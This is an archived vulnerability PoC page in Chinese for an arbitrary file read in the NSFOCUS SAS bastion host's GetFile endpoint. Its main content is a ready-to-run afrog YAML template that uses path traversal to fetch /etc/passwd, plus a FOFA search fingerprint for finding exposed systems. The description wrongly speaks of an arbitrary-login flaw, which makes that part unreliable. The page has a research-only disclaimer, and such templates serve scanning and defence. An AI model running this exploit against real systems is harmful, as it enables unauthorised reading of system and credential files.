---
title: 'nsfocus-sas-getfile-readfile: 绿盟 SAS堡垒机 GetFile 任意文件读取漏洞'
cve: ''
severity: 高危
type: ''
vendor: 绿盟
product: 绿盟SAS
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/nsfocus-sas-getfile-readfile.yaml
biupoc_url: https://poc.biu.life/ti/jv907uSODOjGKNQ1u62gCxLCeeyTNnkhckcxlla84BiwVk7o7W-NQ2q8A3OAZ8CoJAdZ-qV-b3hekkWf8i2M8bNjEgdExq_ZVyV0_gmtpRSdUTSiHiXsKraeCzLgd2bpI5dZ-iOO1y7peW4
references:
- https://www.saury.net/2752.html
- https://peiqi.wgpsec.org/wiki/webapp/%E7%BB%BF%E7%9B%9F/%E7%BB%BF%E7%9B%9F%20SAS%E5%A0%A1%E5%9E%92%E6%9C%BA%20GetFile%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.html
- https://github.com/thatformat/Hvv2023/blob/main/%E7%BB%BF%E7%9B%9F%20SAS%E5%A0%A1%E5%9E%92%E6%9C%BA%20GetFile%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.txt
- https://www.ddpoc.com/DVB-2023-4618.html
- https://cn-sec.com/archives/2033094.html
- https://avd.aliyun.com/detail?id=AVD-2023-1678143
- https://github.com/ibaiw/2023Hvv/blob/main/%E7%BB%BF%E7%9B%9Fsas%E5%AE%89%E5%85%A8%E5%AE%A1%E8%AE%A1%E7%B3%BB%E7%BB%9F%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://bbs.decoyit.com/thread-591-1-1.html
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/iot/%E7%BB%BF%E7%9B%9F-SAS%E5%A0%A1%E5%9E%92%E6%9C%BA-GetFile-%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
---

# nsfocus-sas-getfile-readfile: 绿盟 SAS堡垒机 GetFile 任意文件读取漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/jv907uSODOjGKNQ1u62gCxLCeeyTNnkhckcxlla84BiwVk7o7W-NQ2q8A3OAZ8CoJAdZ-qV-b3hekkWf8i2M8bNjEgdExq_ZVyV0_gmtpRSdUTSiHiXsKraeCzLgd2bpI5dZ-iOO1y7peW4) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：绿盟SAS
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

绿盟堡垒机存在任意用户登录漏洞，攻击者通过漏洞包含 www/local_user.php 实现任意⽤户登录fofa: body="'/needUsbkey.php?username='"

## PoC

```yaml
id: nsfocus-sas-getfile-readfile

info:
  name: 绿盟 SAS堡垒机 GetFile 任意文件读取漏洞
  author: peiqi
  severity: high
  verified: true
  description: |-
    绿盟堡垒机存在任意用户登录漏洞，攻击者通过漏洞包含 www/local_user.php 实现任意⽤户登录
    fofa: body="'/needUsbkey.php?username='"
  reference:
    - https://peiqi.wgpsec.org/wiki/webapp/绿盟/绿盟%20SAS堡垒机%20GetFile%20任意文件读取漏洞.html
  tags: nsfocus,fileread
  created: 2023/08/10

rules:
  r0:
    request:
      method: GET
      path: /webconf/GetFile/index?path=../../../../../../../../../../../../../../etc/passwd
    expression: response.status == 200 && "nos:.*?:[0-9]*:[0-9]*:".bmatches(response.body)
  r1:
    request:
      method: GET
      path: /webconf/GetFile/index``?``path=../../../../../../../../../../../../../../etc/passwd
    expression: response.status == 200 && "nos:.*?:[0-9]*:[0-9]*:".bmatches(response.body)
expression: r0() || r1()
```

独立文件：[`pocs/2025/2025_nsfocus-sas-getfile-readfile-绿盟-sas堡垒机-getfile-任意文件读取漏洞.yaml`](../../pocs/2025/2025_nsfocus-sas-getfile-readfile-绿盟-sas堡垒机-getfile-任意文件读取漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/nsfocus-sas-getfile-readfile.yaml
- https://www.saury.net/2752.html
- https://peiqi.wgpsec.org/wiki/webapp/%E7%BB%BF%E7%9B%9F/%E7%BB%BF%E7%9B%9F%20SAS%E5%A0%A1%E5%9E%92%E6%9C%BA%20GetFile%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.html
- https://github.com/thatformat/Hvv2023/blob/main/%E7%BB%BF%E7%9B%9F%20SAS%E5%A0%A1%E5%9E%92%E6%9C%BA%20GetFile%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.txt
- https://www.ddpoc.com/DVB-2023-4618.html
- https://cn-sec.com/archives/2033094.html
- https://avd.aliyun.com/detail?id=AVD-2023-1678143
- https://github.com/ibaiw/2023Hvv/blob/main/%E7%BB%BF%E7%9B%9Fsas%E5%AE%89%E5%85%A8%E5%AE%A1%E8%AE%A1%E7%B3%BB%E7%BB%9F%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://bbs.decoyit.com/thread-591-1-1.html
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/iot/%E7%BB%BF%E7%9B%9F-SAS%E5%A0%A1%E5%9E%92%E6%9C%BA-GetFile-%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
